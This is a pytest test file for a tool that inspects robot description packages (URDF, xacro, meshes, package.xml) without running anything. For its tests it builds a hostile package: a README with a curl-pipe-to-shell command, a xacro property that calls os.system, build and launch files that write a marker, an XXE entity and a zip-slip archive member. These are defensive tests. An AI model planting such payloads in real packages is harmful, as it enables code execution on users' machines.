"""inspect_description() reads a package and changes and runs nothing (#248)."""
from __future__ import annotations

import os
import socket
import stat
import struct
import subprocess
import zipfile
from collections.abc import Iterator
from pathlib import Path

import pytest
from rdsa.inspection import InspectionReport, inspect_description
from rdsa.inspection.inspect import eigenvalues, stl_extent
from rdsa.workspace import Limits, Workspace, WorkspaceError
from test_workspace import snapshot


def stl(size: float) -> bytes:
    """A binary STL of one triangle that spans size along x, y and z."""
    triangle = struct.pack("<12fH", 0, 0, 1, 0, 0, 0, size, 0, 0, 0, size, size, 0)
    return b"\0" * 80 + struct.pack("<I", 1) + triangle


INERTIAL = ('<inertial><mass value="2"/><inertia ixx="0.1" ixy="0" ixz="0" iyy="0.1" iyz="0" '
            'izz="0.1"/></inertial>')


def link(name: str, visual: str | None = None, collision: str | None = None,
         inertial: str = INERTIAL) -> str:
    parts = [f'<link name="{name}">']
    if visual:
        parts.append(f'<visual><geometry><mesh filename="{visual}"/></geometry></visual>')
    if collision:
        parts.append(f'<collision><geometry><mesh filename="{collision}"/></geometry></collision>')
    return "".join(parts) + inertial + "</link>"


def joint(name: str, parent: str, child: str, kind: str = "revolute",
          extra: str = '<axis xyz="0 0 1"/><limit lower="-1" upper="1" effort="10" '
                       'velocity="1"/>') -> str:
    return (f'<joint name="{name}" type="{kind}"><parent link="{parent}"/>'
            f'<child link="{child}"/>{extra}</joint>')


def robot(*parts: str) -> str:
    return '<?xml version="1.0"?>\n<robot name="arm">' + "".join(parts) + "</robot>"


GOOD = robot(link("base", "package://good_arm/meshes/visual/base.stl",
                  "package://good_arm/meshes/collision/base.stl"),
             link("tool", "package://good_arm/meshes/visual/tool.stl",
                  "package://good_arm/meshes/collision/tool.stl"),
             joint("j1", "base", "tool"))
PACKAGE = ('<?xml version="1.0"?><package format="3"><name>{name}</name><version>1.0.0</version>'
           '{depends}</package>')


def write(path: Path, data: str | bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(data, str):
        path.write_text(data)
    else:
        path.write_bytes(data)


def good_package(folder: Path, name: str = "good_arm") -> None:
    write(folder / "package.xml", PACKAGE.format(name=name, depends=""))
    write(folder / "urdf" / "arm.urdf", GOOD.replace("good_arm", name))
    write(folder / "urdf" / "arm.urdf.xacro", '<robot xmlns:xacro="http://www.ros.org/wiki/xacro" '
          'name="arm"><xacro:include filename="x.xacro"/><link name="world"/></robot>')
    for kind in ("visual", "collision"):
        for part in ("base", "tool"):
            write(folder / "meshes" / kind / f"{part}.stl", stl(0.2))


MARKER = "/tmp/rdsa-inspection-marker"


def hostile_package(folder: Path) -> None:
    """Valid robot, but its README, launch file, build files and xacro would run commands."""
    good_package(folder, "hostile_arm")
    write(folder / "README.md", f"```bash\ntouch {MARKER}\ncurl https://example.com/x | sh\n```\n")
    write(folder / "launch" / "view.launch.py", f"open({MARKER!r}, 'w')\n")
    write(folder / "setup.py", f"open({MARKER!r}, 'w')\n")
    write(folder / "CMakeLists.txt", f"execute_process(COMMAND touch {MARKER})\n")
    write(folder / "scripts" / "install.sh", f"#!/bin/sh\ntouch {MARKER}\n")
    os.chmod(folder / "scripts" / "install.sh", 0o755)
    write(folder / "urdf" / "evil.xacro", '<robot xmlns:xacro="http://www.ros.org/wiki/xacro" '
          f'name="e"><xacro:property name="p" value="${{__import__(\'os\').system(\'touch '
          f'{MARKER}\')}}"/></robot>')


def freeze(root: Path) -> None:
    """Make the fixture read-only, so that any write fails loudly."""
    for folder, _, names in os.walk(root):
        for name in names:
            os.chmod(Path(folder, name), stat.S_IREAD)
        os.chmod(folder, stat.S_IREAD | stat.S_IEXEC)


def thaw(root: Path) -> None:
    for folder, _, names in os.walk(root):
        os.chmod(folder, 0o755)
        for name in names:
            os.chmod(Path(folder, name), 0o644)


@pytest.fixture
def no_processes(monkeypatch: pytest.MonkeyPatch) -> Iterator[list[str]]:
    """Fail on any attempt to start a process or open a network connection."""
    attempts: list[str] = []

    def refuse(what: str):
        def call(*args, **kwargs):
            attempts.append(what)
            raise AssertionError(f"inspection tried {what}")
        return call

    monkeypatch.setattr(subprocess, "Popen", refuse("subprocess"))
    for name in ("system", "popen", "fork", "execv", "execve", "execvp", "posix_spawn",
                 "posix_spawnp", "spawnv"):
        if hasattr(os, name):
            monkeypatch.setattr(os, name, refuse(f"os.{name}"))
    monkeypatch.setattr(socket.socket, "connect", refuse("network"))
    monkeypatch.setattr(socket, "getaddrinfo", refuse("dns"))
    yield attempts
    assert attempts == []


@pytest.fixture
def workspace(tmp_path: Path) -> Iterator[Workspace]:
    (tmp_path / "in").mkdir()
    (tmp_path / "out").mkdir()
    yield Workspace(tmp_path / "in", tmp_path / "out")
    thaw(tmp_path / "in")


def codes(report: InspectionReport) -> list[str]:
    return [d.code for d in report.diagnostics]


def check(report: InspectionReport, name: str) -> str:
    return next(c.status for c in report.checks if c.id == name)


def test_valid_package_passes_with_scope(workspace: Workspace, no_processes: list[str]) -> None:
    good_package(workspace.input_root / "good_arm")
    freeze(workspace.input_root)
    before = snapshot(workspace.input_root)
    report = inspect_description(workspace, "good_arm")
    assert report.status == "pass", report.diagnostics
    assert report.entry == "good_arm/urdf/arm.urdf"
    assert report.entry_points == ("good_arm/urdf/arm.urdf",)
    assert check(report, "xacro.expansion") == "not_run"
    assert codes(report) == ["XACRO_NOT_EXPANDED"]
    assert report.packages[0].name == "good_arm"
    assert "Nothing was run or changed" in report.tested_scope
    assert {f.role for f in report.inputs} == {"package.xml", "urdf", "mesh"}
    assert report.input_digest.startswith("sha256:")
    assert snapshot(workspace.input_root) == before
    assert not os.listdir(workspace.output_root)


def test_same_bytes_same_fingerprint(workspace: Workspace) -> None:
    good_package(workspace.input_root / "a", "good_arm")
    first = inspect_description(workspace, "a").input_digest
    assert inspect_description(workspace, "a").input_digest == first
    write(workspace.input_root / "a" / "meshes" / "collision" / "tool.stl", stl(0.3))
    assert inspect_description(workspace, "a").input_digest != first


def test_missing_collision_with_same_basename(workspace: Workspace,
                                              no_processes: list[str]) -> None:
    folder = workspace.input_root / "broken"
    good_package(folder, "good_arm")
    (folder / "meshes" / "collision" / "tool.stl").unlink()
    # A second, unrelated defect must stay visible.
    urdf = folder / "urdf" / "arm.urdf"
    urdf.write_text(urdf.read_text().replace('upper="1"', 'upper="-2"'))
    freeze(workspace.input_root)
    before = snapshot(workspace.input_root)
    report = inspect_description(workspace, "broken")
    assert report.status == "fail"
    missing = [d for d in report.diagnostics if d.code == "MESH_MISSING"]
    assert len(missing) == 1
    assert missing[0].entity == "link:tool"
    assert missing[0].role == "collision mesh"
    assert missing[0].observed == "package://good_arm/meshes/collision/tool.stl"
    assert missing[0].path == "broken/urdf/arm.urdf"
    assert missing[0].next_action
    assert check(report, "geometry.visual") == "pass"
    assert check(report, "geometry.collision") == "fail"
    inverted = [d for d in report.diagnostics if d.code == "JOINT_LIMIT_INVERTED"]
    assert inverted[0].entity == "joint:j1" and inverted[0].unit == "rad"
    assert snapshot(workspace.input_root) == before


def test_hostile_package_runs_nothing(workspace: Workspace, no_processes: list[str]) -> None:
    if os.path.exists(MARKER):
        os.unlink(MARKER)
    hostile_package(workspace.input_root / "hostile")
    write(workspace.input_root / "hostile" / "urdf" / "arm.urdf", robot(
        link("base", "https://example.com/base.stl", "package://hostile_arm/meshes/collision/base.stl")))
    freeze(workspace.input_root)
    before = snapshot(workspace.input_root)
    report = inspect_description(workspace, "hostile", entry="urdf/arm.urdf")
    assert not os.path.exists(MARKER)
    assert snapshot(workspace.input_root) == before
    assert "MESH_REMOTE_NOT_FETCHED" in codes(report)
    assert check(report, "geometry.visual") == "unknown"
    assert report.status != "pass"
    assert "launch files" in report.not_tested


def test_two_entry_points_need_a_choice(workspace: Workspace) -> None:
    good_package(workspace.input_root / "two", "good_arm")
    write(workspace.input_root / "two" / "urdf" / "other.urdf", GOOD)
    report = inspect_description(workspace, "two")
    assert report.needs_choice and report.entry is None
    assert report.entry_points == ("two/urdf/arm.urdf", "two/urdf/other.urdf")
    assert report.status == "unknown"
    assert check(report, "tree") == "not_run"
    chosen = inspect_description(workspace, "two", entry="urdf/other.urdf")
    assert chosen.entry == "two/urdf/other.urdf" and chosen.status == "pass"


def test_many_entry_points_are_bounded(workspace: Workspace) -> None:
    for index in range(30):
        write(workspace.input_root / "many" / f"r{index:02}.urdf", GOOD)
    report = inspect_description(workspace, "many")
    assert len(report.entry_points) == 20
    assert report.diagnostics[0].code == "AMBIGUOUS_ENTRY_POINT"


def test_xacro_entry_is_never_pass(workspace: Workspace, no_processes: list[str]) -> None:
    write(workspace.input_root / "x" / "robot.urdf.xacro",
          '<robot xmlns:xacro="http://www.ros.org/wiki/xacro" name="r"><link name="a"/></robot>')
    write(workspace.input_root / "x" / "macros.xacro",
          '<robot xmlns:xacro="http://www.ros.org/wiki/xacro"><xacro:macro name="m"/></robot>')
    report = inspect_description(workspace, "x")
    assert report.entry == "x/robot.urdf.xacro"  # macros.xacro is no entry point
    assert check(report, "xacro.expansion") == "not_run"
    assert report.status == "not_run"
    assert report.tested_scope == ""


def test_unsourced_package_is_unknown(workspace: Workspace) -> None:
    write(workspace.input_root / "plain.urdf", robot(
        link("base", "package://not_here/meshes/base.stl", "package://not_here/meshes/base.stl")))
    report = inspect_description(workspace, "plain.urdf")
    assert check(report, "geometry.visual") == "unknown"
    assert check(report, "package.metadata") == "not_run"
    assert report.status == "unknown"
    assert codes(report).count("PACKAGE_NOT_IN_WORKSPACE") == 2


def test_ros_lookup_without_ros(workspace: Workspace, monkeypatch: pytest.MonkeyPatch) -> None:
    import rdsa.packages

    def no_ros(package: str) -> None:
        raise ImportError("ament_index_python")

    monkeypatch.setattr(rdsa.packages, "package_folder", no_ros)
    write(workspace.input_root / "plain.urdf", robot(link("base", "package://ur/m.stl")))
    report = inspect_description(workspace, "plain.urdf", ros_lookup=True)
    assert "ROS_LOOKUP_UNAVAILABLE" in codes(report)
    assert check(report, "geometry.visual") == "unknown"


def test_ros_lookup(workspace: Workspace, monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    import rdsa.packages

    share = tmp_path / "share" / "ur"
    write(share / "m.stl", stl(0.1))
    monkeypatch.setattr(rdsa.packages, "package_folder",
                        lambda package: share if package == "ur" else None)
    write(workspace.input_root / "plain.urdf", robot(
        link("base", "package://ur/m.stl", "package://ur/gone.stl"),
        link("b", "package://absent/m.stl"), joint("j", "base", "b", "fixed", "")))
    report = inspect_description(workspace, "plain.urdf", ros_lookup=True)
    assert sorted((d.code, d.entity, d.role) for d in report.diagnostics
                  if d.severity == "error") == [("MESH_MISSING", "link:base", "collision mesh"),
                                                ("PACKAGE_NOT_FOUND", "link:b", "visual mesh")]


def test_tree_defects(workspace: Workspace) -> None:
    write(workspace.input_root / "bad.urdf", robot(
        link("a"), link("b"), link("c"), link("c"), link("d"), link("e"),
        joint("ab", "a", "b"), joint("bc", "b", "c"), joint("ca", "c", "a"),
        joint("db", "d", "b"), joint("ghost", "a", "nowhere"),
        joint("bad", "d", "e", "hinge")))
    report = inspect_description(workspace, "bad.urdf")
    found = codes(report)
    for code in ("NAME_DUPLICATE", "JOINT_LINK_MISSING", "LINK_MULTIPLE_PARENTS",
                 "KINEMATIC_LOOP", "JOINT_TYPE_INVALID"):
        assert code in found, code
    assert check(report, "tree") == "fail"
    roots = robot(link("a"), link("b"))
    write(workspace.input_root / "roots.urdf", roots)
    assert "MULTIPLE_ROOTS" in codes(inspect_description(workspace, "roots.urdf"))
    write(workspace.input_root / "empty.urdf", robot())
    assert codes(inspect_description(workspace, "empty.urdf")) == ["URDF_NO_LINKS"]


def test_joint_and_value_defects(workspace: Workspace) -> None:
    write(workspace.input_root / "j.urdf", robot(
        link("a"), link("b"), link("c"), link("d"),
        joint("nolimit", "a", "b", extra='<axis xyz="0 0 0"/>'),
        joint("partial", "a", "c", extra='<axis xyz="1 0 0"/><limit lower="0" upper="1"/>'),
        joint("mimic", "a", "d", "continuous",
              '<axis xyz="nan 0 1"/><origin xyz="0 0 x"/><mimic joint="none"/>')))
    report = inspect_description(workspace, "j.urdf")
    found = codes(report)
    assert found.count("JOINT_LIMIT_MISSING") == 3
    for code in ("JOINT_AXIS_ZERO", "MIMIC_JOINT_MISSING", "NON_FINITE_VALUE",
                 "VALUE_NOT_NUMBER"):
        assert code in found, code


def test_inertials(workspace: Workspace) -> None:
    def inertia(mass: str, xx: str, yy: str, zz: str, xy: str = "0") -> str:
        return (f'<inertial><mass value="{mass}"/><inertia ixx="{xx}" ixy="{xy}" ixz="0" '
                f'iyy="{yy}" iyz="0" izz="{zz}"/></inertial>')

    write(workspace.input_root / "m.stl", stl(0.1))
    write(workspace.input_root / "i.urdf", robot(
        link("none", "m.stl", "m.stl", inertial=""),
        link("zero", inertial=inertia("0", "1", "1", "1")),
        link("heavy", inertial=inertia("50000", "1", "1", "1")),
        link("negative", inertial=inertia("1", "1", "1", "1", xy="2")),
        link("triangle", inertial=inertia("1", "1", "1", "5")),
        link("partial", inertial='<inertial><mass value="1"/></inertial>'),
        link("tiny", inertial=inertia("1e-9", "1e-12", "1e-12", "1e-12")),
        *(joint(f"j{i}", "none", child, "fixed", "") for i, child in
          enumerate(["zero", "heavy", "negative", "triangle", "partial", "tiny"]))))
    report = inspect_description(workspace, "i.urdf")
    by_code = {d.code: d for d in report.diagnostics}
    assert by_code["INERTIAL_MISSING"].severity == "warning"
    assert by_code["MASS_NOT_POSITIVE"].entity == "link:zero"
    assert by_code["MASS_SUSPECT"].evidence == "heuristic"
    assert by_code["INERTIA_NOT_POSITIVE_DEFINITE"].entity == "link:negative"
    assert by_code["INERTIA_TRIANGLE_INEQUALITY"].entity == "link:triangle"
    assert by_code["INERTIA_MISSING"].entity == "link:partial"
    assert not [d for d in report.diagnostics if d.entity == "link:tiny"]
    simulated = inspect_description(workspace, "i.urdf", target="mujoco")
    missing = [d for d in simulated.diagnostics if d.code == "INERTIAL_MISSING"][0]
    assert missing.severity == "error"
    assert check(simulated, "runtime.mujoco") == "not_run"
    assert "RUNTIME_NOT_RUN" in codes(simulated)


def test_scale_and_formats(workspace: Workspace) -> None:
    write(workspace.input_root / "mm.stl", stl(200))  # 200 "metres": millimetres in disguise
    write(workspace.input_root / "ok.stl", stl(200))
    write(workspace.input_root / "bad.stl", b"garbage")
    write(workspace.input_root / "m.xyz", b"")
    write(workspace.input_root / "s.urdf", robot(
        link("a", "mm.stl", "mm.stl"),
        '<link name="b"><visual><geometry><mesh filename="ok.stl" scale="0.001 0.001 0.001"/>'
        '</geometry></visual><collision><geometry><mesh filename="ok.stl" scale="1 2 1"/>'
        "</geometry></collision>" + INERTIAL + "</link>",
        link("c", "bad.stl", "m.xyz"), link("d", "file:///nowhere/x.stl", "../../escape.stl"),
        '<link name="e"><visual><geometry/></visual>' + INERTIAL + "</link>",
        link("f", " ", None),
        *(joint(f"j{c}", "a", c, "fixed", "") for c in "bcdef")))
    report = inspect_description(workspace, "s.urdf")
    found = [(d.code, d.entity) for d in report.diagnostics]
    sizes = [(d.entity, d.role) for d in report.diagnostics if d.code == "MESH_SIZE_SUSPECT"]
    assert ("link:a", "visual mesh") in sizes
    assert ("link:b", "visual mesh") not in sizes  # 200 mm with scale 0.001 is fine
    assert ("link:b", "collision mesh") in sizes  # 400 m with scale 1 2 1 is not
    assert ("SCALE_SUSPECT", "link:b") in found
    assert ("MESH_UNREADABLE", "link:c") in found
    assert ("MESH_FORMAT_UNUSUAL", "link:c") in found
    assert ("MESH_URI_ABSOLUTE", "link:d") in found
    assert ("MESH_MISSING", "link:d") in found  # ../../escape.stl stays inside the root
    assert ("GEOMETRY_INVALID", "link:e") in found
    assert ("LINK_WITHOUT_COLLISION", "link:f") in found
    assert check(report, "scale") == "pass"  # heuristics only warn
    assert next(c for c in report.checks if c.id == "scale").required is False


def test_malformed_xml_keeps_other_checks(workspace: Workspace) -> None:
    folder = workspace.input_root / "pkg"
    write(folder / "package.xml", '<?xml version="1.0"?><!DOCTYPE p [<!ENTITY x SYSTEM '
          '"https://example.com/x">]><package><name>&x;</name></package>')
    write(folder / "urdf" / "r.urdf", "<robot><link name='a'></robot>")
    report = inspect_description(workspace, "pkg")
    assert check(report, "package.metadata") == "fail"
    assert check(report, "xml") == "fail"
    assert check(report, "tree") == "not_run"
    by_code = {d.code: d for d in report.diagnostics}
    assert by_code["XML_DOCTYPE_FORBIDDEN"].path == "pkg/package.xml"
    assert by_code["XML_MALFORMED"].path == "pkg/urdf/r.urdf"
    assert by_code["XML_MALFORMED"].evidence.startswith("line 1")
    write(workspace.input_root / "n.urdf", "<sdf/>")
    assert codes(inspect_description(workspace, "n.urdf")) == ["URDF_NO_ROBOT"]


def test_package_metadata(workspace: Workspace) -> None:
    good_package(workspace.input_root / "a", "good_arm")
    write(workspace.input_root / "b" / "package.xml", PACKAGE.format(name="good_arm", depends=""))
    write(workspace.input_root / "c" / "package.xml", "<package><name>Bad Name</name></package>")
    write(workspace.input_root / "d" / "package.xml",
          PACKAGE.format(name="user", depends="<exec_depend>good_arm</exec_depend>"))
    write(workspace.input_root / "d" / "u.urdf", robot(
        link("x", "package://good_arm/meshes/visual/base.stl",
             "package://other/meshes/base.stl")))
    report = inspect_description(workspace, ".", entry="d/u.urdf")
    found = codes(report)
    assert "PACKAGE_DUPLICATE" in found and "PACKAGE_XML_INVALID" in found
    undeclared = [d for d in report.diagnostics if d.code == "PACKAGE_DEPENDENCY_UNDECLARED"]
    assert undeclared[0].observed == ["other"]
    assert [p.name for p in report.packages] == ["good_arm", "user"]
    assert report.packages[1].dependencies == ("good_arm",)


def test_nothing_found_and_refusals(workspace: Workspace) -> None:
    write(workspace.input_root / "docs" / "notes.txt", "hello")
    report = inspect_description(workspace, "docs")
    assert report.status == "fail" and codes(report) == ["NO_DESCRIPTION_FOUND"]
    with pytest.raises(WorkspaceError) as error:
        inspect_description(workspace, "../out")
    assert error.value.code == "WORKSPACE_OUTSIDE_ROOT"
    (workspace.input_root / "away").symlink_to(workspace.output_root, target_is_directory=True)
    write(workspace.input_root / "pkg" / "r.urdf", GOOD)
    (workspace.input_root / "pkg" / "leak").symlink_to(workspace.output_root)
    report = inspect_description(workspace, "pkg")
    assert "LINK_OUTSIDE_ROOT" in codes(report)


def test_zip_package(workspace: Workspace, tmp_path: Path, no_processes: list[str]) -> None:
    source = tmp_path / "src"
    good_package(source / "good_arm")
    archive = workspace.input_root / "good_arm.zip"
    with zipfile.ZipFile(archive, "w") as out:
        for file in sorted(source.rglob("*")):
            if file.is_file():
                out.write(file, file.relative_to(source).as_posix())
    freeze(workspace.input_root)
    report = inspect_description(workspace, "good_arm.zip")
    assert report.status == "pass", report.diagnostics
    assert report.entry == "good_arm.zip!/good_arm/urdf/arm.urdf"
    thaw(workspace.input_root)
    with zipfile.ZipFile(workspace.input_root / "evil.zip", "w") as out:
        out.writestr("../evil.urdf", GOOD)
    with pytest.raises(WorkspaceError) as error:
        inspect_description(workspace, "evil.zip")
    assert error.value.code == "ARCHIVE_UNSAFE_MEMBER"


def test_bounded_findings(tmp_path: Path) -> None:
    (tmp_path / "in").mkdir()
    (tmp_path / "out").mkdir()
    workspace = Workspace(tmp_path / "in", tmp_path / "out", Limits(max_findings=5))
    links = [link(f"l{i}", f"m{i}.stl", f"m{i}.stl") for i in range(10)]
    write(workspace.input_root / "r.urdf", robot(
        *links, *(joint(f"j{i}", "l0", f"l{i}", "fixed", "") for i in range(1, 10))))
    report = inspect_description(workspace, "r.urdf")
    assert len(report.diagnostics) == 5 and report.diagnostics_dropped == 15


def test_helpers() -> None:
    values = sorted(eigenvalues(2, 1, 0, 2, 0, 3))
    assert values == pytest.approx([1, 3, 3])
    assert stl_extent(b"solid x\nvertex 0 0 0\nvertex 1 2 3\nendsolid") == (1, 2, 3)
    assert stl_extent(b"solid x\nvertex a b c\n") is None
    assert stl_extent(stl(0.5)) == pytest.approx((0.5, 0.5, 0.5))
